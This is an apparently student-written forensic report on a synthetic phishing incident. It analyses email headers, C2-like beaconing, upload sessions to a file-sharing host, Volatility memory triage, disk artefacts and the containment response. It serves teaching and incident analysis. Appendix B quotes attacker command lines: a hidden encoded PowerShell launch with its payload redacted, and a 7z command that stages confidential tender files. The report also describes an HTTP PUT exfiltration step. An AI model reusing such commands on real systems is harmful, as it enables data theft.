## Executive Summary

Evidence supports a phishing-led compromise of project manager L. Patel’s workstation, WS-LPATEL, on 17 September 2026. A supplier-themed email led to a review page and viewer ZIP download, followed by hidden PowerShell, scheduled-task persistence, access to five confidential North Sea Array Expansion files and outbound traffic to an unapproved file-sharing service.

Twelve short TLS sessions to telemetry-sync.example followed a near five-minute pattern. Two wired upload sessions to vaultshare-files.example carried an estimated 48,649,688 TCP payload bytes, matching the DLP alert. The resumed session ended with a proxy HTTP 200 response, so upload completion at network/proxy level is probable. Remote retention of a file matching the EDR archive hash is not proven because TLS content is encrypted and no remote receipt is available.

Wireshark/TShark, Sleuth Kit and Autopsy were run on the supplied evidence. Memory conclusions rely on the supplied Volatility 3 triage export because the raw 8 GB memory image was not included. The reduced 32 MiB disk image and source discrepancies limit the conclusions.


## Task 1 – Evidence Handling and Integrity

The original St Mary’s assessment archive was retained unchanged and extracted into a separate working area. Its recorded size is 438,732 bytes; its MD5 is 68107101bb02ff23fc0cc8dd0adeef92 and its SHA-256 is 341f3a1029f166313f4a61efafc3be8ca46e37916df9d405164b9a319616c15f. The supplementary manifest was checked against the extracted PCAPNG, workstation image and Volatility triage export. Their SHA-256 values matched the manifest.

### Evidence Collected

For Task 1, GNU coreutils 9.7 calculated MD5 and SHA-256 for Task1_Evidence_Sample.txt and a separate analysis copy. The sample is 3,328 bytes. The commands used were md5sum and sha256sum on the source, followed by the same commands on the working copy.

| Item | MD5 | SHA-256 |
|---|---|---|
| Task1_Evidence_Sample.txt | 1a7782c4976c7eb47509d26ad332cf06 | 32fa2d8537d2a1479fc0d25c5a9d4bd2601d961a1750e76144e0296efab293d5 |
| Analysis copy | 1a7782c4976c7eb47509d26ad332cf06 | 32fa2d8537d2a1479fc0d25c5a9d4bd2601d961a1750e76144e0296efab293d5 |

### Forensic soundness and chain of custody

The matching values show that the compared source and working copy are bit-for-bit identical at the time of checking. SHA-256 is the stronger integrity control because MD5 is vulnerable to deliberate collision attacks; MD5 is retained because it is requested by the assessment and remains useful for comparison with older records. A hash does not prove who created a file, when it was created, whether the original acquisition was complete, or whether the source was already altered before collection.

Forensic soundness also depends on handling. Originals should be preserved read-only; each transfer, examination and export should be logged; and analysis should be performed on verified copies. The evidence register should identify each item, source, collector, date/time, acquisition method, hash, storage location and access history. Clock offsets and timezone should be recorded before a master timeline is built. A write blocker should be used for offline disk acquisition where appropriate. The incident log states that the later NVMe E01 image was acquired through a hardware write blocker and passed verification.

A hostname error in the evidence register was corrected by a signed, timestamped amendment while retaining the original entry. This preserves the audit trail and is preferable to silently overwriting a record. The evidence archive is a synthetic assessment dataset, and no independent real-world custody history was supplied. This report therefore records only the handling checks that can be verified; it does not invent collector names, transfer signatures or earlier custody events. Appendix A contains the hash transcript and evidence register.


## Task 2 – Case Review and Investigation Plan

The investigation concerns WS-LPATEL and the North Sea Array Expansion tender. Objectives are to identify initial access, reconstruct execution/persistence, determine what was staged, assess the outbound transfer and evaluate response actions.

Sources include MAIL-GW1, DNS-SRV1, PROXY-SVR1, FILES-SRV1, DLP01, EDR-SRV1, IDP01 and FIREWALL-EDGE1. The workstation used wired address 10.24.16.57 and Wi-Fi address 10.24.17.57; both interfaces matter to containment.

The method preserves originals, hashes verified copies, correlates sources and states limitations. This follows NIST SP 800-86 [1].

| Evidence source | Question and method | Limitation |
|---|---|---|
| Phishing EML | Sender alignment, headers, attachment and URL; MIME/header review | Does not prove user intent |
| PCAPNG and network log | DNS, beaconing, upload and interface changes; Wireshark/TShark | TLS is encrypted; 128-byte snap length |
| Memory notes and triage export | Processes, commands, sockets and persistence; supplied Volatility 3 output | Raw 8 GB image not supplied |
| Workstation image | Filesystem and deleted entries; Autopsy and Sleuth Kit | Reduced 32 MiB teaching image |
| Incident log | Containment, identity and acquisition sequence; timeline correlation | Some response actions altered evidence |
| Appendices D and E | Chronology anchors and IOC cross-check | Contextual aids, not independent proof |

### Forensic process model

| Stage | Action and output |
|---|---|
| Identification | Define the incident, scope, relevant devices and evidence sources |
| Preservation | Secure originals, record custody and prevent avoidable changes |
| Acquisition | Create forensic copies and record MD5/SHA-256 values |
| Examination | Review email, network, memory/EDR and disk artefacts with suitable tools |
| Analysis | Normalise timestamps, correlate independent records and test alternative explanations |
| Reporting | Separate facts from interpretation, grade confidence and state limitations |

Network, proxy, DNS and DLP logs use UTC; memory notes and incident-response logs use BST (UTC+1). The email Date header is BST and Received headers are UTC. The chronology is shown in BST, retaining source times where needed. Conflicts are reported, not silently corrected.


The practical examination used GNU coreutils 9.7 for hashes, Wireshark/TShark 4.2.2 for the PCAPNG, Sleuth Kit 4.15.0 for filesystem examination and Autopsy 4.23.1 for case creation, image import and ingest. Python was used to parse the email and verify the decoded attachment. The supplied Volatility 3 triage export and memory notes were reviewed; Volatility was not rerun against a raw memory image because the 8 GB dump was not supplied. This approach follows the preservation and analysis principles in NIST SP 800-86 [1].


## Task 3 – Forensic Analysis and Correlation

### 4.1 Email and Initial Access

The email arrived at 08:44:58 BST. The visible From was aaron.mills@greengrid-energy.co.uk, while Return-Path, Reply-To and Message-ID used greengrid-docs.example. SPF and DKIM passed for greengrid-docs.example, but DMARC failed for the visible From domain. These results do not authenticate the displayed sender.

The 512-byte HTML attachment links to secure-greengrid.example/review?ref=RNL-4821. Endpoint and network records show it opened at 08:47:46, Edge launched from Outlook at 08:47:52, DNS resolved the review domain at 08:48:01, the proxy connected at 08:48:03 and a viewer ZIP downloaded at 08:49:11 BST. This supports phishing-led initial access. No supplied evidence confirms whether the user entered credentials.

### 4.2 Network and C2 / Exfiltration Analysis

The PCAPNG contains 34,857 packets; 34,794 are truncated by its 128-byte snap length. TLS application data remains encrypted, limiting payload inspection.

Twelve short TLS sessions to 203.0.113.44:443 occur between 08:51:04 and 09:46:07 BST. Their mean interval is 300.27 seconds (range 295–308). The first nine use wired IP 10.24.16.57 and the last three use Wi-Fi IP 10.24.17.57. DNS maps the endpoint to telemetry-sync.example; supplied memory triage links it to powershell.exe PID 6124 and the recovered script fragment. The timing and cross-source correlation support a high-confidence C2-like interpretation, although the encrypted commands cannot be read from the PCAP.

The file-sharing destination vaultshare-files.example resolves to 192.0.2.145. Three upload conversations are relevant:

| Session | BST interval | TCP payload bytes | Evidence |
|---|---|---:|---|
| VS-7781, wired | 09:13:17–09:17:02 | 32,505,856 | Upstream reset |
| VS-7782, wired | 09:17:18–09:19:07 | 16,143,832 | Resume header, FIN and proxy HTTP 200 |
| VS-7790, Wi-Fi | 09:34:11–09:34:44 | 2,097,152 | DLP reset/block |

The two wired sessions total 48,649,688 bytes, matching the 09:20:05 BST DLP alert. EDR records a 48,371,944-byte archive; the 277,744-byte difference may reflect transport overhead or retransmissions and does not identify the remote file's contents.

The first session reset. The resumed second session ended with FIN and proxy HTTP 200, supporting probable network/proxy completion. Remote possession of an archive matching the EDR hash is unconfirmed because TLS is encrypted and no remote receipt/hash exists. The first DLP alert was alert-only.

A later Wi-Fi attempt transferred 2,097,152 bytes before DLP reset it, showing wired-only quarantine was insufficient. The rare-destination alert for LAB-ENG07 and 198.51.100.199 was later linked to an approved test service. The legitimate supplier portal at 198.51.100.201 is separate from the phishing infrastructure.

| Finding | Supporting evidence | Interpretation and confidence |
|---|---|---|
| Sender mismatch | From differs from Return-Path/Reply-To; DMARC fail | Phishing indicator; high |
| Review-page sequence | HTML URL, DNS, Edge launch and ZIP download | Initial access route; high |
| Repeated TLS sessions | 12 sessions; mean 300.27-second interval; memory/DNS correlation | C2-like beaconing; high, encrypted content unavailable |
| Wired upload | 48,649,688 TCP payload bytes; resume marker, FIN and proxy HTTP 200 | Probable upload completion; remote file/hash not confirmed |
| Wi-Fi attempt | 2 MiB flow reset after wired quarantine | Initial isolation incomplete; high |
| PowerShell and task | Encoded command, process records and TelemetrySync task | Suspicious execution/persistence; high with timestamp/PID conflicts |
| Disk artefacts | Cached HTML, viewer ZIP, deleted entries and reduced ZIP | Corroborating traces; image is reduced |

### 4.3 Memory, Execution and Persistence

Supplied triage records show hidden, encoded powershell.exe PID 6124 starting at about 08:50 BST. The recovered command fragment contacts telemetry-sync.example, checks for SMR_Tender_2026-09-17.zip and sends it by HTTP PUT to vaultshare-files.example. This aligns with the repeated TLS sessions.

Five confidential files were accessed: NSAE_Tender_Pricing_v7.xlsx, WTG_Cable_Route_RevC.dwg, Risk_Register_Internal.xlsx, Bid_Strategy_Notes.docx and Supplier_Discount_Schedule.xlsx. A separate client-questions PDF is marked PUBLIC. EDR records a 48,371,944-byte ZIP with SHA-256 88b0f6d88be6e264f741728d8f0c60c3d0b581d3d50f5f9eaf2a2fa0a6c31f24.

TelemetrySync has a logon trigger and hidden PowerShell action for C:\\Users\\lpatel\\AppData\\Roaming\\sync.ps1, repeating every 15 minutes for four hours. The OneDrive Run entry is likely legitimate. The WmiPrvSE RWX heuristic maps to a signed EDR sensor plugin and is not proof of injection.

Examiner records differ on PowerShell start time (08:50:18/08:50:22 BST) and 7z PID (7884/6880). The network log supports PID 7884 at 09:09:12. These conflicts remain explicit; command line, process name and archive artefact provide stronger correlation than PID alone.

### 4.4 File and Disk Artefacts

The supplied image is a reduced 32 MiB FAT16 teaching image, not the full NVMe. It has MBR signature 55 AA and a type 0x0E FAT16 LBA partition from sector 2048, with 512-byte sectors and label SMR_EVID26. Autopsy independently imported this image into the native case and completed ingest job 0. Its Data Source Integrity module returned SHA-256 `86642653e7260df019e0f137d665398f888e597a23ce8e54a2a3bd18918a9ed3`, matching the manifest and the earlier working-copy verification. Autopsy logs also record that Edge artefacts could not be parsed on the non-Windows runner and that the Prefetch parser executable returned permission denied; these are tool limitations, not proof that the source image lacks those artefacts.

Sleuth Kit lists a 282-byte cached Tender_Clarification_17Sep.html page (08:47:52 BST), a 417-byte viewer ZIP (08:49:10), deleted script and TelemetrySync task entries, and a 1,259-byte reduced ZIP (09:11:32). The cached HTML contains the suspicious review URL but differs from the 512-byte email attachment.

The deleted script entry is named YNC.PS1 because its first character is missing. Its content calls itself an inert synthetic training artefact and has a different SHA-256 from the EDR quarantine hash; it is not the malicious script. The task XML points to sync.ps1, but its 08:51:02 timestamp differs from the 08:54:11 memory note. The 1,259-byte ZIP is a placeholder, not the 48,371,944-byte EDR archive. Absence from this reduced image does not prove absence from the original workstation.



## Task 4 – Incident Response Evaluation

The DLP policy detected encrypted archive uploads but initially ran in alert-only mode. The first wired transfer had started before the 09:20:05 BST alert, so detection did not prevent it. Confidential archive uploads to unapproved services should be blocked or held for approval, with controlled exceptions.

Only the wired port was first quarantined. Wi-Fi renewed its lease and transferred 2 MiB before DLP reset it. Isolation should be confirmed across wired, Wi-Fi, VPN and other interfaces.

PowerShell termination, script quarantine and task deletion preceded memory acquisition, reducing volatile evidence. Where safe, preserve scripts, hashes and volatile data first. This follows ACPO principles on avoiding alteration, competent access and audit trails [3].

Later actions were stronger: sessions were revoked, the password reset and all-adapter EDR containment applied. Memory was acquired before shutdown; NVMe imaging used a hardware write blocker and passed verification. A hostname error in the evidence register was corrected by a signed amendment while retaining the original. The broad file-sharing block also affected a supplier portal, so emergency rules need approval, time limits and rollback. This fits NIST SP 800-61 Rev. 3's wider risk-management approach [2].

| Time (BST) | Action | Outcome and forensic impact | Evaluation |
|---|---|---|---|
| 09:20 | DLP high-severity alert | Alert-only; wired upload had already started | Block or hold unapproved archive uploads |
| 09:31 | Wired port quarantine | Wi-Fi remained active | Check every adapter before declaring isolation |
| 09:32–09:34 | Wi-Fi lease; 2 MiB attempt reset | Egress persisted until DLP reset | Verify containment using network telemetry |
| 09:38–09:40 | PowerShell terminated; script quarantined; task deleted | Volatile and persistence evidence altered before memory capture | Preserve artefacts first where safe |
| 09:43–09:48 | Sessions revoked, password reset, all-adapter EDR isolation | Full containment applied | Record identity and egress audit logs |
| 10:02–10:06 | Memory acquisition | Acquired after remediation; hash verified | State post-remediation limits |
| 10:28–11:41 | NVMe E01 imaging | Hardware write blocker; verification passed | Retain image and verification records |


The incident log also records that a broad newly registered file-sharing block later affected an established supplier portal. The rule was narrowed after review. Emergency controls should be specific, time-limited and monitored for business impact, with a named approver and rollback path. The signed evidence-register amendment retained the original entry and provides a better audit trail than a silent edit.

The response broadly follows the containment, eradication and recovery aims in NIST SP 800-61 Rev. 3 [2], but the alert-only DLP policy and wired-only isolation were inadequate. The main improvement is a preservation checklist: export volatile EDR telemetry, acquire memory, preserve scripts and task definitions, hash the copies, then terminate or quarantine where safe. If immediate containment cannot wait, the responder should record why, what changed and which artefacts may have been lost.


## Task 5 – Reporting and Reflection

### Consolidated timeline (BST)

| Time | Event | Main source |
|---|---|---|
| 08:44:58 | Supplier-themed email delivered | EML and mail log |
| 08:47:52–08:49:11 | HTML opened, Edge launched and viewer ZIP downloaded | EDR, DNS and proxy logs |
| 08:50:18–08:54:11 | Hidden PowerShell and TelemetrySync task recorded; source times differ | Memory notes and triage export |
| 09:09:12–09:11:33 | 7z archive process and EDR archive record | Network log and memory records |
| 09:13:17–09:19:07 | Two wired upload sessions; second proxy response 200 | PCAPNG and proxy log |
| 09:20:05–09:34:44 | DLP alert, wired quarantine, Wi-Fi renewal and 2 MiB attempt | DLP and incident logs |
| 09:38:17–09:48:01 | Process/task remediation, identity protection and all-adapter containment | EDR, identity and incident logs |
| 10:02:14–10:05:51 | Memory acquisition after remediation | Incident log |
| 10:28:11–11:41:22 | E01 acquisition and verification | Incident log |
| 12:08:15–12:18:33 | Broad file-sharing block affected supplier portal; rule narrowed | Incident log |

All times are BST (UTC+1). Network, proxy, DNS and DLP source times are UTC; the timeline is normalised without concealing source discrepancies.


### Conclusion, recommendations and reflection

### 7.1 Conclusion and Impact

The evidence supports a phishing-led compromise of WS-LPATEL, hidden PowerShell execution, periodic C2-like traffic, access to five confidential files, archive creation and an upload attempt. The two wired sessions and proxy HTTP 200 support probable upload completion, but not confirmed remote possession of a file matching the EDR hash. The later Wi-Fi attempt was reset. Exposed material could affect tender pricing, engineering, risk, bid strategy and supplier negotiations; downstream use is not established.

### 7.2 Recommendations

1. **Email/web:** enforce DMARC alignment; quarantine lookalike review domains and risky HTML/archive attachments.
2. **PowerShell:** restrict hidden/encoded execution; enable Script Block Logging, Module Logging and AMSI.
3. **DLP:** block or hold confidential archive uploads to unapproved services; retain proxy receipts.
4. **Isolation:** verify wired, Wi-Fi, VPN and secondary interfaces before declaring containment.
5. **Preservation:** retain scripts, task XML, hashes and volatile data before automated remediation where safe.
6. **Identity:** revoke sessions, reset credentials when indicated and enforce phishing-resistant MFA.
7. **Evidence:** synchronise clocks, record timezones, hash copies and document signed register amendments.
8. **Training:** rehearse multi-interface isolation, preservation decisions and confidence-based reporting.

### 7.3 Ethical and Legal Reflection

The case contains employee activity and confidential records. Collection should be relevant, access restricted and retention defined. UK GDPR Article 5 requires data minimisation, integrity and confidentiality [4]; the Data Protection Act 2018 supplements the framework [5]. Unrelated personal data and bearer tokens are excluded.

Facts must remain separate from interpretation. The deleted disk-image script is an inert marker, not the EDR-quarantined script. Memory records disagree on process IDs and start times, and the task timestamps differ. Retaining these discrepancies lets another analyst assess the same evidence.



## References

[1] Kent, K., Chevalier, S., Grance, T. and Dang, H. (2006). *Guide to Integrating Forensic Techniques into Incident Response*. NIST Special Publication 800-86. https://doi.org/10.6028/NIST.SP.800-86

[2] Nelson, A., Rekhi, S., Souppaya, M. and Scarfone, K. (2025). *Incident Response Recommendations and Considerations for Cybersecurity Risk Management: A CSF 2.0 Community Profile*. NIST Special Publication 800-61 Revision 3. https://doi.org/10.6028/NIST.SP.800-61r3

[3] Association of Chief Police Officers (2012). *Good Practice Guide for Digital Evidence*, Version 5. College of Policing Library. https://library.college.police.uk/docs/acpo/digital-evidence-2012.pdf

[4] UK General Data Protection Regulation, Article 5, Principles relating to processing of personal data. https://www.legislation.gov.uk/eur/2016/679/article/5

[5] Data Protection Act 2018. https://www.legislation.gov.uk/ukpga/2018/12/contents

<!-- CPS6004 final portfolio source; generated Word/PDF files are built from this file. -->

---

# Appendices

## Appendix A. Evidence integrity and toolchain


**Tool versions, source hashes and working-copy verification**

~~~text
CPS6004 Linux forensic execution
2026-12-04T11:59:21+00:00

Wireshark 4.2.2 (Git v4.2.2 packaged as 4.2.2-1.1build3).

TShark (Wireshark) 4.2.2 (Git v4.2.2 packaged as 4.2.2-1.1build3).

The Sleuth Kit ver 4.15.0
The Sleuth Kit ver 4.15.0
The Sleuth Kit ver 4.15.0

Dataset source hashes:
Task3_Network_Capture.pcapng: OK
Task3_Workstation_Image.dd: OK
Task3_Volatility3_Triage_Output.txt: OK
Supplementary_Evidence_README.txt: OK

Full extracted dataset SHA256 manifest:
f275591288ef1dc48408815f11a21b08c54a7412f81817a948a4bf0af7c46d85  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Appendix_D_Forensic_Timeline_Master_Reference.txt
a67c26d2deeba6a7a03e7a456fdc39bc6ba0a2ebb96bd8443eb8f1faf1d12248  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Appendix_E_Analyst_Summary_Sheet.txt
bd95ea1e2d48d23a961fe91529dc2643bfe67860e12ca00de099b28114be1cf1  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Supplementary_Evidence_README.txt
db6bc95e10f396c67fd27c723eef30ad046fe794b5cd4bbcbeb7fa3d541d1c0b  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Supplementary_Evidence_SHA256.txt
32fa2d8537d2a1479fc0d25c5a9d4bd2601d961a1750e76144e0296efab293d5  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task1_Evidence_Sample.txt
f0d65215c3cceecf32039883f7eb5637c029edfc768ae4a6ff359d027913b7da  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task2_Case_Description.pdf
bbf0d24339b900926df53e5c2eb7fd0acec3ae1cc79fe1d9cb283e864028426e  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_MemoryDump_Notes.txt
6a02dac05ee12a1421cb9c4e57432892ba9613f2ba508214e15bc00a8bd43cca  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Network_Capture.pcapng
2ad8effa2cb71381fcabe993b40da96dad5893a154c2e9fe5192c9accd77b0bd  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Network_Log.txt
b6f3bacc118d948b8270f50db8ac357087feb0ed75534b136279164bf72bbc47  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Phish_Alert.eml
ff96ce990fc86fe5b593cfc1051e982061c99aadbb31bcff83a7dae536db1e16  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Volatility3_Triage_Output.txt
86642653e7260df019e0f137d665398f888e597a23ce8e54a2a3bd18918a9ed3  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Workstation_Image.dd
44cbf33fcb090e0e91b265161cd8599dadbd971cdd176c71d13781b6d07afcbe  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task4_Incident_Log_St Marys.txt
b0616c9fca76e18cf6fec0b673a15d5c4a59e5ed28b1e55bfe64be1347dc7425  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task5_Forensic_Report_Template.docx

Network capture and disk image hashes:
d792031fe05ac0940716369d9d1e5765  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Network_Capture.pcapng
ccd2c69180c6ce5057b3ef4d3b7bdf08  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Workstation_Image.dd
6a02dac05ee12a1421cb9c4e57432892ba9613f2ba508214e15bc00a8bd43cca  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Network_Capture.pcapng
86642653e7260df019e0f137d665398f888e597a23ce8e54a2a3bd18918a9ed3  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Workstation_Image.dd

Task 1 evidence hashes:
1a7782c4976c7eb47509d26ad332cf06  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task1_Evidence_Sample.txt
32fa2d8537d2a1479fc0d25c5a9d4bd2601d961a1750e76144e0296efab293d5  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task1_Evidence_Sample.txt
Working-copy verification:
1a7782c4976c7eb47509d26ad332cf06  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/Task1_Evidence_Sample_working_copy.txt
32fa2d8537d2a1479fc0d25c5a9d4bd2601d961a1750e76144e0296efab293d5  /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/Task1_Evidence_Sample_working_copy.txt

~~~

**Evidence register**

~~~text
Evidence ID,Item,Size bytes,MD5,SHA-256,Repository source,Notes
EV-01,Original assessment dataset ZIP,438732,68107101bb02ff23fc0cc8dd0adeef92,341f3a1029f166313f4a61efafc3be8ca46e37916df9d405164b9a319616c15f,data/CPS6004_Assessment1_St Marys_Dataset.zip,Original archive retained unchanged
EV-02,Task1 evidence sample,3328,1a7782c4976c7eb47509d26ad332cf06,32fa2d8537d2a1479fc0d25c5a9d4bd2601d961a1750e76144e0296efab293d5,CPS6004_Assessment1_St Marys_Dataset/Task1_Evidence_Sample.txt,Working-copy hash matched the supplied source
EV-03,Task2 case description PDF,122065,294577c1e5444cc9e3c08ff0a24bed43,f0d65215c3cceecf32039883f7eb5637c029edfc768ae4a6ff359d027913b7da,CPS6004_Assessment1_St Marys_Dataset/Task2_Case_Description.pdf,Case instructions and scope
EV-04,Task3 network capture PCAPNG,5573152,d792031fe05ac0940716369d9d1e5765,6a02dac05ee12a1421cb9c4e57432892ba9613f2ba508214e15bc00a8bd43cca,CPS6004_Assessment1_St Marys_Dataset/Task3_Network_Capture.pcapng,Manifest-verified packet capture
EV-05,Task3 workstation image DD,33554432,ccd2c69180c6ce5057b3ef4d3b7bdf08,86642653e7260df019e0f137d665398f888e597a23ce8e54a2a3bd18918a9ed3,CPS6004_Assessment1_St Marys_Dataset/Task3_Workstation_Image.dd,Reduced 32 MiB teaching image; not the full NVMe
EV-06,Task3 phishing email EML,3216,40f87eed7c07df139e552451c4bfdb05,b6f3bacc118d948b8270f50db8ac357087feb0ed75534b136279164bf72bbc47,CPS6004_Assessment1_St Marys_Dataset/Task3_Phish_Alert.eml,Attachment separately hashed after MIME decoding
EV-07,Task3 memory dump notes,11494,b41fdf8531309fd00f7fe5c1729e9c93,bbf0d24339b900926df53e5c2eb7fd0acec3ae1cc79fe1d9cb283e864028426e,CPS6004_Assessment1_St Marys_Dataset/Task3_MemoryDump_Notes.txt,Notes supplied; raw 8 GiB memory image not included
EV-08,Task3 Volatility3 triage export,3489,4ac6e5b5e416bb42d7a48f370dbdd259,ff96ce990fc86fe5b593cfc1051e982061c99aadbb31bcff83a7dae536db1e16,CPS6004_Assessment1_St Marys_Dataset/Task3_Volatility3_Triage_Output.txt,Supplied text export; not a fresh raw-memory analysis
EV-09,Task4 incident log,10195,d8cc89465600fee0c69d02e28a4bfece,44cbf33fcb090e0e91b265161cd8599dadbd971cdd176c71d13781b6d07afcbe,CPS6004_Assessment1_St Marys_Dataset/Task4_Incident_Log_St Marys.txt,Incident response record
EV-10,Supplementary support pack ZIP,328550,not recorded,not recorded,data/CPS6004_Evidence_Support_Pack.zip,Reference pack only; supplied parser illustrations are not software screenshots; do not use as application evidence

~~~

## Appendix B. Selected forensic outputs


**Email header and attachment analysis**

~~~text
From: Aaron Mills - GreenGrid Procurement <aaron.mills@greengrid-energy.co.uk>
Return-Path: <notifications@greengrid-docs.example>
Reply-To: tenderdesk@greengrid-docs.example
To: Leena Patel <lpatel@stmarysrenewables.co.uk>
Subject: RE: North Sea Array - tender clarification and revised cable schedule
Date: Thu, 17 Sep 2026 08:44:41 +0100
Message-ID: <RNL-4821-170926@greengrid-docs.example>
Authentication-Results: MAIL-GW1.stmarysrenewables.internal;    spf=pass smtp.mailfrom=greengrid-docs.example;    dkim=pass header.d=greengrid-docs.example header.s=s1;    dmarc=fail (p=reject) header.from=greengrid-energy.co.uk

Attachment: Tender_Clarification_17Sep.html
Content-Type: text/html
Decoded bytes: 512
SHA256: ac4d5f2498cbf96f1f140873b8cedc8446a75047bcfed8c05ad19cc344300bf9

~~~

**Supplied Volatility 3 triage export**

~~~text
CPS6004 - Volatility 3 Triage Export (Synthetic)
Case: INC-2026-441 | Host: WS-LPATEL
Source memory acquisition: WS-LPATEL_20260917.mem (8,589,934,592 bytes)
Acquisition completed: 17 Sep 2026 10:05:51 BST
SHA256: 4ebc7bf2cdf2cb5ba194a9f79bbd7f5486d5018c701497189c28eef69408baf3

IMPORTANT: This is a supplied examiner triage export generated from the original memory acquisition.
The full 8 GB memory image is not included in the student archive. Treat this output as one evidence source and correlate it with Task3_MemoryDump_Notes.txt and other artefacts.

[windows.pslist.PsList]
PID    PPID   ImageFileName       Threads  Handles  Session  CreateTime (BST)        ExitTime
884    760    explorer.exe        62       2140     1        2026-09-17 08:11:42     -
4020   884    OUTLOOK.EXE         48       1611     1        2026-09-17 08:12:09     -
5208   4020   msedge.exe          37       1012     1        2026-09-17 08:47:52     -
6124   884    powershell.exe      0        -        1        2026-09-17 08:50:18     2026-09-17 09:38:17
7884   6124   7z.exe              0        -        1        2026-09-17 09:09:12     2026-09-17 09:11:34
6760   884    OneDrive.exe        31       902      1        2026-09-17 08:11:51     -

[windows.cmdline.CmdLine]
PID  Process          Args
5208 msedge.exe       "C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --single-argument file:///C:/Users/lpatel/AppData/Local/Microsoft/Windows/INetCache/Content.Outlook/.../Tender_Clarification_17Sep.html
6124 powershell.exe   powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand <redacted-for-training>
7884 7z.exe           7z.exe a -tzip C:\Users\lpatel\AppData\Local\Temp\SMR_Tender_2026-09-17.zip C:\Users\lpatel\AppData\Local\Temp\NSAE_work\*
6760 OneDrive.exe     "C:\Program Files\Microsoft OneDrive\OneDrive.exe" /background

[windows.netscan.NetScan]
Offset             Proto  LocalAddr      LocalPort ForeignAddr      ForeignPort State        PID   Owner
0x9f010010         TCPv4  10.24.17.57    53409     203.0.113.44     443         CLOSED       6124  powershell.exe
0x9f010190         TCPv4  10.24.17.57    54111     192.0.2.145      443         CLOSED       6124  powershell.exe
0x9f011200         TCPv4  10.24.17.57    51122     192.0.2.40       443         ESTABLISHED  6760  OneDrive.exe
0x9f011a90         TCPv4  10.24.17.57    49721     192.0.2.30       443         CLOSED       5208  msedge.exe

[windows.filescan.FileScan - selected]
0x7e1101a0  \Users\lpatel\AppData\Local\Temp\SMR_Tender_2026-09-17.zip
0x7e114bc0  \Users\lpatel\AppData\Roaming\sync.ps1
0x7e118800  \Users\lpatel\Downloads\Tender_Clarification_Viewer.zip
0x7e11c2a0  \Windows\System32\Tasks\Microsoft\Windows\Update\TelemetrySync
0x7e11d840  \Users\lpatel\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\OneDrive.lnk

[windows.registry.printkey.PrintKey - selected]
Hive Offset  Key                                                      Last Write (BST)
0xb9012000   HKCU\Software\Microsoft\Windows\CurrentVersion\Run    2026-09-01 11:04:33
Values:
  OneDrive = "C:\Program Files\Microsoft OneDrive\OneDrive.exe" /background
Note: no TelemetrySync value observed in Run key. Scheduled-task persistence should be assessed separately.

[Analyst caveat]
Memory capture occurred after PID 6124 was terminated and after EDR quarantined sync.ps1 and deleted the TelemetrySync scheduled task. Absence from a live list is therefore not evidence that the artefact never existed.

~~~

**Memory examiner notes**

~~~text
VOLATILITY3 / EDR MEMORY TRIAGE NOTES - SYNTHETIC TRAINING ARTEFACT
Case ID: SMR-FOR26-0917
Host: WS-LPATEL
User: SMR\lpatel (lpatel@stmarysrenewables.co.uk)
Memory image: WS-LPATEL_20260917.mem
Capture completed: 17 Sep 2026 10:05:51 BST (09:05:51 UTC)
Endpoint artefact timestamps in this file are BST (UTC+1) unless explicitly marked.

IMPORTANT CONTEXT
- The suspicious PowerShell process had been terminated by EDR before memory acquisition.
- These notes combine surviving memory structures, EDR live-response output cached in memory, command-history remnants and selected strings.
- Absence of a process from the final pslist output does not prove that it did not execute earlier.

